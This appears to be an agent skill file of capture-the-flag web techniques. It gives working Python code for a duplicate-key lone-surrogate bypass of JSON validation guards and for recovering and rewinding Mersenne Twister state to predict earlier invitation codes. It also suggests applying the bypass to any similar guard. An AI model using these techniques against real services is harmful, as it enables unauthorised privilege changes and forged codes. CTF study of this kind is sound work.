---
name: ctf-json-surrogate-prng
description: Use when web JSON guards block a value or codes.
---

# JSON Surrogate-Key Bypass + MT19937 Rewind

Two reusable techniques proven on FlagYard NOSJ (Insane, Web).

## 1. Lone-surrogate duplicate-key to sneak a forbidden value past a JSON guard

When a JSON API rejects a value explicitly ("You cannot set 'activated' to true")
yet validation is key-based, try a **lone UTF-16 surrogate appended to a
duplicate key** of the same field. Interpreting parsers truncate the invalid
lone surrogate, so the guard's key-normalization only ever sees the legitimate
`false` copy, but the stored/consuming value keeps the `true` copy.

```python
body = json.dumps({
    'username': u, 'password': 'Pass123!', 'bio': 'b',
    'activated': False,
    'activated\udb00': True,   # lone surrogate — do NOT pre-encode to real bytes
})
posts = requests.post(url + '/register/seller', data=body,
                      headers={'Content-Type': 'application/json'})
# -> 200, and later login succeeds (account is active)
```

Rules:
- Send the `\udb00` as a JSON escape in the wire bytes (leave `json.dumps` to
  emit it); writing the real UTF-8 bytes breaks the trick.
- Post-condition: verify by attempting the privileged login (302) — a plain
  `200` is NOT proof.
- Probe the same idea on any "can't set X to true"-style guard: duplicate the
  gated key, first copy the safe value, second copy the forbidden value plus a
  trailing lone surrogate `\udb00`..`\udfff`.

## 2. MT19937/Python `random` rewind to recover earlier invitation/PIN codes

If the server returns a contiguous run of deterministic codes and you must
produce EARLIER codes (e.g. a flag-worthy code was minted before the visible
window), recover and rewind the Mersenne Twister state.

```python
from randcrack import RandCrack
codes = [...]          # >=624 sequential 32-bit outputs from the server
rc = RandCrack()
for v in codes[:624]: rc.submit(v)             # recover internal state
assert [rc.predict_getrandbits(32) for _ in range(len(codes)-624)] == codes[624:]
rc.offset(-(624 + len(codes)))                  # rewind PAST the observed window
prev = [rc.predict_getrandbits(32) for _ in range(len(codes))]
# then submit each `prev` value to the consuming endpoint until it returns the flag
```

Rules:
- Install deps cleanly on PEP-668 hosts: `uv run --with requests --with randcrack python3 solve.py`
  (python3 pip is often version-mismatched / blocked by PEP 668).
- Validate with an over-sampled prediction BEFORE trusting a rewind: submit the
  first 624, predict the rest, require an exact match against the server dump.
- `offset()` takes a NEGATIVE offset to move the generation index back through
  the recovered state; `predict_getrandbits(32)` then yields earlier outputs.
- If `randcrack` is unavailable, implement untemper + twist from the 624
  recovered `(state[i] = untemper(output[i]))` words (z3 works for the
  inverse-twist step).

## Pitfalls
- Route fuzzing missed `POST /get_buyer_invitation` here; a gated route that
  405s on GET but 200s on POST with a specific body is the giveaway. Probe all
  methods + bodies on endpoints that return non-404.
- A static flag in a public writeup for the same challenge name can be
  **per-instance** — always verify live, never paste the writeup's flag.
